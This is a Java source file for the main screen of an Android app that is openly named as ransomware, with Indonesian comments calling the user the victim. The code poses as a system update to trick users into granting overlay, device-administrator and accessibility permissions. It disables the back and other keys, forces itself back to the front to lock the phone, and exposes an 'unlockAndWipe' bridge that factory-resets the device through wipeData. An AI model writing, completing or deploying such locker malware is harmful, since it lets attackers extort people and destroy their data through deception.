package com.ariel.ransomware;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.webkit.JavascriptInterface;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.Toast;

public class MainActivity extends Activity {
    private WebView webView;
    private DevicePolicyManager dpm;
    private ComponentName adminComponent;
    private Handler handler = new Handler();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN);

        dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        adminComponent = new ComponentName(this, DeviceAdmin.class);

        webView = new WebView(this);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setMediaPlaybackRequiresUserGesture(false); 
        webView.setWebViewClient(new WebViewClient());
        
        webView.addJavascriptInterface(new DeviceInfo(), "AndroidDevice");
        webView.loadUrl("file:///android_asset/index.html");
        setContentView(webView);

        // JEDA 2 DETIK BIAR KORBAN NGELIAT "LOADING" DULU
        handler.postDelayed(() -> {
            mintaIzinOverlay();
        }, 2000);
    }

    private void mintaIzinOverlay() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (!Settings.canDrawOverlays(this)) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
                startActivity(intent);
                Toast.makeText(this, "Menginstal pembaruan sistem...", Toast.LENGTH_SHORT).show();
            } else {
                startService(new Intent(this, OverlayService.class));
                mintaIzinAdmin();
            }
        } else {
            startService(new Intent(this, OverlayService.class));
            mintaIzinAdmin();
        }
    }

    private void mintaIzinAdmin() {
        if (!dpm.isAdminActive(adminComponent)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Diperlukan untuk mengamankan pembaruan sistem.");
            startActivity(intent);
            Toast.makeText(this, "Mengamankan sistem...", Toast.LENGTH_SHORT).show();
        } else {
            mintaIzinAksesibilitas();
        }
    }

    private void mintaIzinAksesibilitas() {
        if (!isAccessibilityServiceEnabled()) {
            Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(intent);
            Toast.makeText(this, "Ketuk 'System Update' di daftar untuk menyelesaikan!", Toast.LENGTH_LONG).show();
        }
    }

    private boolean isAccessibilityServiceEnabled() {
        String prefString = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return prefString != null && prefString.contains(getPackageName() + "/" + LockService.class.getName());
    }

    public class DeviceInfo {
        @JavascriptInterface public String getBrand() { return Build.BRAND; }
        @JavascriptInterface public String getModel() { return Build.MODEL; }
        @JavascriptInterface public String getAndroidVersion() { return Build.VERSION.RELEASE; }
        
        @JavascriptInterface 
        public void unlockAndWipe() {
            runOnUiThread(() -> {
                try {
                    stopService(new Intent(MainActivity.this, OverlayService.class));
                    
                    if (dpm.isAdminActive(adminComponent)) {
                        dpm.wipeData(0); 
                    } else {
                        Intent uninstallIntent = new Intent(Intent.ACTION_DELETE);
                        uninstallIntent.setData(Uri.parse("package:" + getPackageName()));
                        startActivity(uninstallIntent);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
                finishAffinity();
                System.exit(0);
            });
        }
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        return true; 
    }

    @Override
    public void onBackPressed() {}

    @Override
    protected void onPause() {
        super.onPause();
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }

    @Override
    protected void onResume() {
        super.onResume();
        // Begitu korban balik dari setting aksesibilitas, langsung lock
        if (isAccessibilityServiceEnabled()) {
            startService(new Intent(this, OverlayService.class));
        }
    }
}
